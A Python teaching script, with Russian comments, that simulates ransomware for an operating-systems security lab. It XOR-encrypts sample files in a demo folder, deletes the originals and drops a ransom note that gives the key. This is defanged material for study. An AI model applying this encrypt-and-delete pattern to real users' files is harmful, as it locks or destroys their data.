#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Учебная имитация ransomware для лабораторной работы
по безопасности операционных систем.

ВНИМАНИЕ:
- Работает ТОЛЬКО внутри папки ransomware_demo
- Не трогает системные файлы и другие директории
- Предназначена исключительно для демонстрации в виртуальной машине
"""

import os
import sys
import base64
import time
from pathlib import Path

# === Настройки (можно менять) ===
DEMO_DIR = Path("ransomware_demo")          # Рабочая папка
EXTENSION = ".locked"                       # Расширение "зашифрованных" файлов
RANSOM_NOTE = "README_DECRYPT.txt"          # Имя записки
KEY = b"UniversityLab2026"                  # Учебный ключ (очень простой)

def xor_crypt(data: bytes, key: bytes) -> bytes:
    """Простое XOR-шифрование (учебное, легко обратимое)."""
    key_len = len(key)
    return bytes([b ^ key[i % key_len] for i, b in enumerate(data)])

def create_demo_files():
    """Создаёт тестовые файлы для демонстрации."""
    DEMO_DIR.mkdir(exist_ok=True)
    
    samples = {
        "document1.txt": "Это важный учебный документ.\nСекретные данные лабораторной работы.",
        "photo.jpg": b"FAKE_JPEG_DATA_FOR_DEMO" * 20,          # "бинарный" файл
        "report.docx": "Отчёт по безопасности ОС\nСтудент: Иванов И.И.",
        "notes.md": "# Заметки\n- Изучить ransomware\n- Разобрать механизм шифрования",
        "data.csv": "id,name,value\n1,test,100\n2,demo,200"
    }
    
    print("[*] Создаю тестовые файлы...")
    for name, content in samples.items():
        path = DEMO_DIR / name
        if isinstance(content, bytes):
            # str(path) добавлен для совместимости со старыми версиями Python
            with open(str(path), "wb") as f:
                f.write(content)
        else:
            with open(str(path), "w", encoding="utf-8") as f:
                f.write(content)
        print("    + {}".format(path))

def encrypt_file(filepath: Path):
    """«Шифрует» один файл."""
    try:
        with open(str(filepath), "rb") as f:
            data = f.read()
        
        encrypted = xor_crypt(data, KEY)
        encoded = base64.b64encode(encrypted)
        
        new_path = filepath.with_suffix(filepath.suffix + EXTENSION)
        with open(str(new_path), "wb") as f:
            f.write(encoded)
        
        filepath.unlink()  # удаляем оригинал
        return True
    except Exception as e:
        print("[!] Ошибка при шифровании {}: {}".format(filepath, e))
        return False

def decrypt_file(filepath: Path):
    """Расшифровывает один файл."""
    try:
        with open(str(filepath), "rb") as f:
            encoded = f.read()
        
        encrypted = base64.b64decode(encoded)
        decrypted = xor_crypt(encrypted, KEY)
        
        # Убираем .locked
        original_name = str(filepath).replace(EXTENSION, "")
        with open(original_name, "wb") as f:
            f.write(decrypted)
        
        filepath.unlink()
        return True
    except Exception as e:
        print("[!] Ошибка при расшифровке {}: {}".format(filepath, e))
        return False

def drop_ransom_note():
    """Создаёт «записку» вымогателя."""
    note = """
============================================================
          ВАШИ ФАЙЛЫ ЗАШИФРОВАНЫ (УЧЕБНАЯ ИМИТАЦИЯ)
============================================================

Это демонстрация работы ransomware в рамках лабораторной
работы по безопасности операционных систем.

Все файлы в папке {} были «зашифрованы».

Чтобы расшифровать файлы, запустите программу с параметром:
    python3 {} --decrypt

Учебный ключ: {}

============================================================
Не используйте этот код во вред!
============================================================
""".format(DEMO_DIR, sys.argv[0], KEY.decode())
    
    note_path = DEMO_DIR / RANSOM_NOTE
    with open(str(note_path), "w", encoding="utf-8") as f:
        f.write(note)
    print("[+] Создана записка: {}".format(note_path))

def encrypt_all():
    """Основной процесс «атаки»."""
    if not DEMO_DIR.exists():
        create_demo_files()
    
    print("\n[*] Начинаю сканирование файлов...")
    time.sleep(1)
    
    files = [f for f in DEMO_DIR.iterdir() 
             if f.is_file() and not f.name.endswith(EXTENSION) 
             and f.name != RANSOM_NOTE]
    
    if not files:
        print("[!] Нет файлов для шифрования.")
        return
    
    print("[*] Найдено файлов: {}".format(len(files)))
    for f in files:
        print("    Шифрую: {}".format(f.name))
        time.sleep(0.4)          # имитация работы
        encrypt_file(f)
    
    drop_ransom_note()
    print("\n[+] Имитация шифрования завершена.")
    print("[+] Посмотрите содержимое папки: {}".format(DEMO_DIR.resolve()))

def decrypt_all():
    """Расшифровка всех файлов."""
    if not DEMO_DIR.exists():
        print("[!] Папка ransomware_demo не найдена.")
        return
    
    files = list(DEMO_DIR.glob("*{}".format(EXTENSION)))
    if not files:
        print("[!] Зашифрованных файлов не найдено.")
        return
    
    print("[*] Найдено зашифрованных файлов: {}".format(len(files)))
    for f in files:
        print("    Расшифровываю: {}".format(f.name))
        decrypt_file(f)
    
    # Удаляем записку
    note = DEMO_DIR / RANSOM_NOTE
    if note.exists():
        note.unlink()
    
    print("\n[+] Расшифровка завершена.")

def show_status():
    """Показывает текущее состояние папки."""
    if not DEMO_DIR.exists():
        print("[*] Папка ransomware_demo ещё не создана.")
        return
    
    print("\nСодержимое {}:".format(DEMO_DIR))
    for item in sorted(DEMO_DIR.iterdir()):
        size = item.stat().st_size if item.is_file() else 0
        print("  {:<40} {:>8} байт".format(item.name, size))

def main():
    print("=" * 60)
    print("  Учебная имитация ransomware")
    print("  Только для лабораторных работ в виртуальной машине!")
    print("=" * 60)
    
    if len(sys.argv) > 1:
        arg = sys.argv[1].lower()
        if arg in ("--decrypt", "-d"):
            decrypt_all()
        elif arg in ("--status", "-s"):
            show_status()
        elif arg in ("--help", "-h"):
            print("""
Использование:
  python3 ransomware_sim.py          — создать тестовые файлы и «зашифровать»
  python3 ransomware_sim.py --decrypt — расшифровать файлы
  python3 ransomware_sim.py --status  — показать содержимое папки
""")
        else:
            print("Неизвестный параметр: {}".format(arg))
    else:
        encrypt_all()
        show_status()

if __name__ == "__main__":
    main()
